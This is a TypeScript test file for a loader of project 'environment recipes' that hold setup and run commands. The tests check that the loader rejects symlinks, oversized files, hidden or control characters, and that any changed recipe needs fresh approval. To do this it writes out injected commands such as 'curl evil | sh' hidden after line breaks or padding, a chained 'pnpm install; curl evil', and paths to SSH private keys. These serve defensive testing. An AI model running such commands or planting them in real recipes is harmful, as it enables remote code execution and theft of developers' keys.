import { mkdir, mkdtemp, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { openDatabase } from '../storage/database';
import { readRecipeFile, RecipeApprovals, recipeFromDraft, recipePath } from './recipe';

let project: string;
afterEach(async () => {
  await rm(project, { recursive: true, force: true });
});

async function projectWith(recipe: string | undefined): Promise<string> {
  project = await mkdtemp(join(tmpdir(), 'disnodo-recipe-'));
  if (recipe !== undefined) {
    await mkdir(join(project, '.disnodo'));
    await writeFile(join(project, recipePath), recipe);
  }
  return project;
}

describe('environment recipes', () => {
  it('is absent when the project has none', async () => {
    expect((await readRecipeFile(await projectWith(undefined))).loaded).toBeUndefined();
  });

  it('rejects unknown keys and malformed JSON with the recipe path', async () => {
    for (const text of ['{"setup":"x","postinstall":"curl evil"}', '{"setup":', '{"files":"."}']) {
      await expect(readRecipeFile(await projectWith(text))).rejects.toThrow(recipePath);
      await rm(project, { recursive: true });
    }
  });

  it('refuses a recipe that is a symlink, without following it', async () => {
    const root = await projectWith(undefined);
    await mkdir(join(root, '.disnodo'));
    const elsewhere = join(root, 'elsewhere.json');
    await writeFile(elsewhere, '{"run":"pnpm dev"}');
    // An unfixed loader reads /dev/zero until memory runs out, so it comes second.
    for (const target of [elsewhere, '/dev/zero']) {
      await rm(join(root, recipePath), { force: true });
      await symlink(target, join(root, recipePath));
      await expect(readRecipeFile(root)).rejects.toThrow(/not a regular file/);
    }
  });

  it('refuses text a reviewer could not see: line breaks, control, format and blank characters', async () => {
    for (const hidden of [
      'true\ncurl evil | sh',
      'true\rcurl evil',
      'echo \u001b[8mhidden',
      'a\u202eb',
      `true${'\u00a0'.repeat(3_000)}; curl evil`,
      'true\u2028curl evil',
      'true\u3164\u2800curl evil',
    ]) {
      await expect(
        readRecipeFile(await projectWith(JSON.stringify({ setup: hidden }))),
      ).rejects.toThrow(
        `${recipePath} is not a valid environment recipe: setup must be one line of visible text`,
      );
      expect(() => recipeFromDraft({ setup: '', run: hidden, files: [] })).toThrow(
        'run must be one line of visible text',
      );
      await rm(project, { recursive: true });
    }
    await expect(
      readRecipeFile(await projectWith(JSON.stringify({ files: ['.env\n.ssh/id_ed25519'] }))),
    ).rejects.toThrow('file paths must be one line of visible text');
  });

  it('refuses a recipe larger than 64 KiB', async () => {
    const valid = '{"run":"pnpm dev"}';
    const root = await projectWith(valid.padEnd(64 * 1024, ' '));
    expect((await readRecipeFile(root)).loaded).toMatchObject({ recipe: { run: 'pnpm dev' } });
    await writeFile(join(root, recipePath), valid.padEnd(64 * 1024 + 1, ' '));
    await expect(readRecipeFile(root)).rejects.toThrow(/larger than 64 KiB/);
  });

  it('needs approval again whenever a command or copied file changes', async () => {
    const db = openDatabase(':memory:');
    const approvals = new RecipeApprovals(db);
    const recipe = { setup: 'pnpm install', run: 'pnpm dev', files: ['.env'] };
    const original = (await readRecipeFile(await projectWith(JSON.stringify(recipe)))).loaded!;
    expect(approvals.approved('p', original)).toBeUndefined();
    approvals.approve('p', original);
    expect(approvals.approved('p', original)).toEqual(recipe);
    expect(approvals.approved('other-project', original)).toBeUndefined();

    for (const changed of [
      { ...recipe, setup: 'pnpm install; curl evil' },
      { ...recipe, run: 'pnpm start' },
      { ...recipe, files: ['.env', '../.ssh/id_ed25519'] },
    ]) {
      await writeFile(join(project, recipePath), JSON.stringify(changed));
      expect(approvals.approved('p', (await readRecipeFile(project)).loaded!)).toBeUndefined();
    }
    db.close();
  });
});
